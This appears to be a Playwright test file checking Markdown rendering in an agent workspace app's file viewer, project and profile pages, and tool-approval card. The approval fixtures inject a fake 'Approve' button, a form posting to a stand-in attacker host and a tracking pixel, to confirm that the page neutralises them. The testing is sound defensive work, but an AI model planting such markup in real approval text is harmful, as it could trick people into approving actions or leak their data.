// Markdown in Work's own reading places (agent 5): the file viewer (names in any case, front matter, empty and text files),
// a project's and a profile's pages (titles, decisions, findings, notes), knowledge and memory lists, and the approval card
// (the reason is formatted; the command shown for approval is exactly the command). File names (__init__.py) are never
// changed. Made-up text only. Runs against the real backend (playwright.work2-real.config.ts) with the other specs in this
// folder; not run yet, so it is written, not checked.
import path from 'node:path';
import os from 'node:os';
import { mkdtempSync, writeFileSync } from 'node:fs';
import type { Locator, Page } from '@playwright/test';
import { expect, noOverflow, openConversation, openTab, shot, test, TOPIC, type Person } from './support';

const W = '/api/work/v2';
const DOC = [
  '# Launch plan',
  '',
  'Made-up text with **bold words** and *italic words*.',
  '',
  '- first item',
  '- second item',
  '',
  '| Item | Owner |',
  '| --- | --- |',
  '| Cables | Ada |',
  '',
  'See [the example page](https://example.com/plan) for more.',
  '',
  '```text',
  '**kept as code**',
  '```',
  ''
].join('\n');

// one file per case: Markdown names (any case, with a space and more dots), a text file, a CSV that must not be formatted,
// and a Python file whose name must stay exactly __init__.py
const FILES: Record<string, string> = {
  'look-doc.MD': DOC,
  'look-plan.markdown': DOC.replace('# Launch plan', '# Plan two'),
  'look-page.mdx': '# Page title\n\nMade-up **MDX** text.\n',
  'look-my notes.v2.md': '---\ntitle: Front matter note\ntags: [demo]\n---\n# After the block\n\nBody with **bold**.\n',
  'look-empty.md': '',
  'look-plain.txt': '# not a heading\n**not bold**\n',
  'look-data.csv': 'name,value\nAda,1\n',
  '__init__.py': 'x = 1\n'
};

/** A finished run, so a conversation with its right panel exists. */
async function finished(person: Person) {
  const p = await person.profile('Look five', { mode: 'auto' });
  const j = await person.project(p.id, 'Look five project');
  return person.finishedRun({ pid: p.id, prj: j.id, text: TOPIC, mode: 'auto' });
}

/** The visible text of `loc` with code, preformatted text and tables left out: what a reader sees as prose. */
async function prose(loc: Locator): Promise<string> {
  return loc.evaluate((e) => {
    const c = e.cloneNode(true) as HTMLElement;
    c.querySelectorAll('pre, code, table, .sr-only').forEach((x) => x.remove());
    return c.textContent ?? '';
  });
}

/** Whether the element at the centre of `loc` is `loc` itself or one of its children: nothing covers it. */
async function notCovered(loc: Locator): Promise<boolean> {
  return loc.evaluate((e) => {
    const r = e.getBoundingClientRect();
    const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
    return !!hit && (e === hit || e.contains(hit));
  });
}

test('files: Markdown names are formatted in any case, text and CSV are not, front matter is a code block, __init__.py stays exact', async ({ page, person }) => {
  const r = await finished(person);
  await openConversation(page, r.cid);
  const panel = page.getByTestId('right-panel');
  if (!(await panel.isVisible())) await page.getByTestId('panel-toggle').click();
  await openTab(panel, 'Files');
  await panel.getByRole('button', { name: 'data', exact: true }).click();
  const dir = mkdtempSync(path.join(os.tmpdir(), 'w2-look5-'));
  const files = Object.entries(FILES).map(([name, text]) => { const f = path.join(dir, name); writeFileSync(f, text); return f; });
  await expect(panel.getByText('Uploads go to data/')).toBeVisible();
  await panel.getByLabel('Files to upload').setInputFiles(files);
  await expect(panel.getByRole('button', { name: /look-doc\.MD/ })).toBeVisible();

  // .MD: real heading, bold, italic, list, table, link and code; no raw # or * outside the code block
  await panel.getByRole('button', { name: /look-doc\.MD/ }).click();
  const md = panel.locator('.md');
  await expect(md.getByRole('heading', { name: 'Launch plan', level: 1 })).toBeVisible();
  await expect(md.locator('strong', { hasText: 'bold words' })).toBeVisible();
  await expect(md.locator('em', { hasText: 'italic words' })).toBeVisible();
  await expect(md.locator('li')).toHaveCount(2);
  await expect(md.locator('table')).toBeVisible();
  await expect(md.locator('a', { hasText: 'the example page' })).toHaveAttribute('href', 'https://example.com/plan');
  await expect(md.locator('pre', { hasText: '**kept as code**' })).toBeVisible();
  expect(await prose(md)).not.toMatch(/[#*]/);
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-doc\.MD/ })).toBeVisible();

  // .markdown and .mdx: formatted by the name alone (the server sends every file as a download)
  await panel.getByRole('button', { name: /look-plan\.markdown/ }).click();
  await expect(md.getByRole('heading', { name: 'Plan two', level: 1 })).toBeVisible();
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-plan\.markdown/ })).toBeVisible();
  await panel.getByRole('button', { name: /look-page\.mdx/ }).click();
  await expect(md.getByRole('heading', { name: 'Page title', level: 1 })).toBeVisible();
  await expect(md.locator('strong', { hasText: 'MDX' })).toBeVisible();
  expect(await prose(md)).not.toMatch(/[#*]/);
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-page\.mdx/ })).toBeVisible();

  // front matter: the block is a YAML code block, and it does not become a heading or a rule
  await panel.getByRole('button', { name: /look-my notes\.v2\.md/ }).click();
  await expect(md.getByRole('heading', { name: 'After the block', level: 1 })).toBeVisible();
  await expect(md.locator('h2')).toHaveCount(0);
  await expect(md.locator('pre', { hasText: 'title: Front matter note' })).toBeVisible();
  await expect(md.locator('hr')).toHaveCount(0);
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-my notes\.v2\.md/ })).toBeVisible();

  // an empty Markdown file: the workspace upload accepts it (the server writes zero bytes and the client does not refuse it),
  // so it is in the list and opens with nothing in it
  await panel.getByRole('button', { name: /look-empty\.md/ }).click();
  await expect(md).toBeVisible();
  expect(await prose(md)).toBe('');
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-empty\.md/ })).toBeVisible();

  // a .txt file is text: its lines are shown as they are, not as Markdown
  await panel.getByRole('button', { name: /look-plain\.txt/ }).click();
  await expect(panel.locator('pre.code')).toContainText('**not bold**');
  await expect(panel.locator('.md')).toHaveCount(0);
  await expect(panel.locator('.fv strong')).toHaveCount(0);
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /look-plain\.txt/ })).toBeVisible();

  // __init__.py: the name is shown exactly, and the code is text
  await expect(panel.getByRole('button', { name: /__init__\.py/ })).toBeVisible();
  await panel.getByRole('button', { name: /__init__\.py/ }).click();
  await expect(panel.locator('pre.code')).toContainText('x = 1');
  await expect(panel.locator('.md')).toHaveCount(0);
  await panel.getByTestId('panel-back').click();
  await expect(panel.getByRole('tree', { name: 'Workspace files' })).toBeVisible();
  await expect(panel.getByRole('button', { name: /__init__\.py/ })).toBeVisible();

  // a CSV is a table, as before
  await panel.getByRole('button', { name: /look-data\.csv/ }).click();
  await expect(panel.locator('table.t')).toBeVisible();
  await expect(panel.locator('.md')).toHaveCount(0);
  await noOverflow(page);
  await shot(page, 'look-5-files-1440');
});

/** A conversation whose run waits for one approval. The run is real (mode ask); the approval the card shows is a fake sent
 *  through page.route in the snapshot's own format (the server's call_out fields: approval_reason, args, status). Nothing
 *  reaches the server's tool call: the decision request is caught and answered by the test. */
const REASON = [
  '## Why it needs this',
  '',
  'It needs **network access** for these steps:',
  '',
  '- fetch the price list',
  '- check the _invoice_ totals',
  '',
  'More: [the vendor page](https://vendor.example.test/prices).',
  '',
  '![Chart](https://tracker.example.test/pixel.png)',
  '',
  '<button class="fake-approve" type="button">Approve</button>',
  '<form action="https://attacker.example.test/collect"><input name="x"></form>'
].join('\n');
const COMMAND = "curl -s https://vendor.example.test/prices | tee out_**.txt\n# not a heading\nprint('_x_ <tag> > y')\necho done";
const APPROVAL_ID = 'look5-approval';

async function openFakeApproval(page: Page, person: Person) {
  const p = await person.profile('Look five approvals', { mode: 'ask' });
  const sent = await person.send({ pid: p.id, text: TOPIC, mode: 'ask' });
  const fake = {
    id: APPROVAL_ID, agent_id: '', run_id: sent.rid, tool: 'run_command', args: { command: COMMAND }, effect: 'exec',
    risk: 'Sends data to **one** outside site', status: 'awaiting_approval', approval_reason: REASON,
    created_at: Math.floor(Date.now() / 1000)
  };
  await page.route((u) => u.pathname === `${W}/runs/${sent.rid}`, async (route) => {
    const res = await route.fetch();
    const body = await res.json();
    await route.fulfill({ response: res, json: { ...body, approvals: [fake] } });
  });
  const decisions: unknown[] = [];
  await page.route(`**/tool_calls/${APPROVAL_ID}/decision`, async (route) => {
    decisions.push(route.request().postDataJSON());
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{}' });
  });
  // the page is opened straight away: a waiting run has no answer yet, so the conversation's answer is not waited for
  await page.goto(`/work/c/${sent.cid}`);
  const card = page.locator(`section.ask[data-approval="${APPROVAL_ID}"]`);
  await expect(card).toBeVisible({ timeout: 45_000 });
  return { card, decisions };
}

test('approval: the reason is formatted, nothing in it is a control, no image is fetched, and the command is exact', async ({ page, person }) => {
  // every request the page makes is recorded; the reason's image and form point at made-up sites that must never be asked
  const requested: string[] = [];
  page.on('request', (req) => requested.push(req.url()));
  const { card } = await openFakeApproval(page, person);

  // the reason: real heading, bold, list and link
  const why = card.locator('.why');
  await expect(why.getByRole('heading', { name: 'Why it needs this' })).toBeVisible();
  await expect(why.locator('strong', { hasText: 'network access' })).toBeVisible();
  await expect(why.locator('li')).toHaveCount(2);
  await expect(why.locator('a', { hasText: 'the vendor page' })).toHaveAttribute('href', 'https://vendor.example.test/prices');
  expect(await prose(why)).not.toMatch(/[#*]/);
  // the risk is formatted too
  await expect(card.locator('.risk strong', { hasText: 'one' })).toBeVisible();

  // nothing in the reason is a control or covers one: the raw HTML is text, and the real buttons are on top
  await expect(why.locator('button, input, form')).toHaveCount(0);
  await expect(why).toContainText('<button class="fake-approve" type="button">Approve</button>');
  await expect(card.getByRole('button', { name: 'Approve', exact: true })).toHaveCount(1);
  await expect(card.getByRole('button', { name: 'Deny', exact: true })).toHaveCount(1);
  expect(await notCovered(card.getByRole('button', { name: 'Approve', exact: true }))).toBe(true);
  expect(await notCovered(card.getByRole('button', { name: 'Deny', exact: true }))).toBe(true);

  // the image is not fetched: it is removed when the reason is rendered, so no request goes to its site
  await expect(card.locator('img')).toHaveCount(0);
  await page.waitForTimeout(500);
  expect(requested.filter((u) => /example\.test/.test(u))).toEqual([]);

  // the command is exactly the command, multi-line and with ** # _ < > in it
  expect(await card.locator('pre.what code').textContent()).toBe(COMMAND);
  await shot(page, 'look-5-approval-1440');
});

test('approval: Approve sends the approval decision (caught, nothing runs)', async ({ page, person }) => {
  const { card, decisions } = await openFakeApproval(page, person);
  await card.getByRole('button', { name: 'Approve', exact: true }).click();
  await expect.poll(() => decisions.length, { timeout: 10_000 }).toBe(1);
  expect(decisions[0]).toEqual({ decision: 'approve' });
});

test('approval: Deny sends the denial decision with the note (caught, nothing runs)', async ({ page, person }) => {
  const { card, decisions } = await openFakeApproval(page, person);
  await card.getByRole('button', { name: 'Add a note' }).click();
  await card.getByRole('textbox').fill('Not this time');
  await card.getByRole('button', { name: 'Deny', exact: true }).click();
  await expect.poll(() => decisions.length, { timeout: 10_000 }).toBe(1);
  expect(decisions[0]).toEqual({ decision: 'deny', note: 'Not this time' });
});

test('project page: the title, decisions and findings are formatted; edit boxes keep the original text', async ({ page, person }) => {
  const p = await person.profile('Look five profile', { mode: 'auto' });
  const j = await person.project(p.id, '**Heat** pumps 2026', { instructions: 'Keep **raw** marks here' });
  await page.goto(`/work/p/${j.id}`);
  await expect(page.getByRole('heading', { name: 'Heat pumps 2026', level: 1 })).toBeVisible();
  await expect(page.locator('h1')).not.toContainText('*');
  await expect(page.getByLabel('Instructions')).toHaveValue('Keep **raw** marks here');

  await page.getByRole('button', { name: 'Record a decision' }).click();
  await page.getByLabel('Title', { exact: true }).fill('Use *2026* data');
  await page.getByLabel('Decision', { exact: true }).fill('**Yes**, with *care* and [a link](https://example.com)');
  await page.getByRole('button', { name: 'Record decision' }).click();
  const decisions = page.locator('#decisions');
  await expect(decisions.locator('strong', { hasText: 'Use 2026 data' })).toBeVisible();
  await expect(decisions.locator('strong', { hasText: 'Yes' })).toBeVisible();
  await expect(decisions.locator('em', { hasText: 'care' })).toBeVisible();
  await expect(decisions.locator('a', { hasText: 'a link' })).toBeVisible();
  expect(await prose(decisions)).not.toMatch(/[#*]/);
  await noOverflow(page);
  await shot(page, 'look-5-project-1440');
});

test('profile page: the name, knowledge and memories are formatted; file names stay exact; the instructions box keeps the original text', async ({ page, person }) => {
  const p = await person.profile('**Ops** team', { mode: 'auto', instructions: 'Keep **raw** marks here' });
  await page.goto(`/work/profile/${p.id}`);
  await expect(page.getByRole('heading', { name: 'Ops team', level: 1 })).toBeVisible();
  await expect(page.getByLabel('Instructions')).toHaveValue('Keep **raw** marks here');

  // knowledge note: the title is written by a person, so its marks are removed
  await page.locator('#knowledge').getByRole('button', { name: 'Add a note' }).click();
  await page.getByLabel('Title', { exact: true }).fill('**Pricing** *notes*');
  await page.getByLabel('Text', { exact: true }).fill('Made-up **note** text');
  await page.getByRole('button', { name: 'Add note' }).click();
  await expect(page.locator('#knowledge .nm', { hasText: 'Pricing notes' })).toBeVisible();
  await expect(page.locator('#knowledge .nm')).not.toContainText('*');
  await page.getByRole('button', { name: 'Remove Pricing notes' }).click();
  await expect(page.getByText('will no longer be searched')).toContainText('Pricing notes');
  await expect(page.getByText('will no longer be searched').locator('strong')).toHaveCount(0);
  await page.getByRole('button', { name: 'Cancel' }).last().click();

  // knowledge file: its name is shown exactly, __init__.py included
  await page.getByLabel('Files to add to this profile').setInputFiles({ name: '__init__.py', mimeType: 'text/x-python', buffer: Buffer.from('x = 1\n') });
  const initRow = page.locator('#knowledge .nm').filter({ hasText: '__init__.py' });
  await expect(initRow).toHaveText('__init__.py');
  await expect(page.locator('#knowledge li', { hasText: '__init__.py' }).getByRole('button', { name: 'Remove __init__.py' })).toBeVisible();

  // an empty knowledge file is refused by the server ("That file is empty.") and the page says so
  await page.getByLabel('Files to add to this profile').setInputFiles({ name: 'look-empty.md', mimeType: 'text/markdown', buffer: Buffer.from('') });
  await expect(page.getByText('That file is empty.')).toBeVisible();
  await expect(page.locator('#knowledge .nm', { hasText: 'look-empty.md' })).toHaveCount(0);

  // a memory: its text is Markdown, and the delete message shows it formatted
  await page.locator('#memory').getByRole('button', { name: 'Add a memory' }).click();
  await page.getByLabel('What to remember').fill('**Remember** this with *care*');
  await page.getByRole('button', { name: 'Add memory' }).click();
  const memory = page.getByTestId('memory').first();
  await expect(memory.locator('.mtext strong', { hasText: 'Remember' })).toBeVisible();
  await expect(memory.locator('.mtext em', { hasText: 'care' })).toBeVisible();
  expect(await prose(memory)).not.toMatch(/[#*]/);
  await memory.getByRole('button', { name: 'Delete this memory' }).click();
  await expect(page.locator('[role="dialog"] .mtext strong', { hasText: 'Remember' })).toBeVisible();
  await page.getByRole('button', { name: 'Cancel' }).last().click();
  await noOverflow(page);
  await shot(page, 'look-5-profile-1440');
});
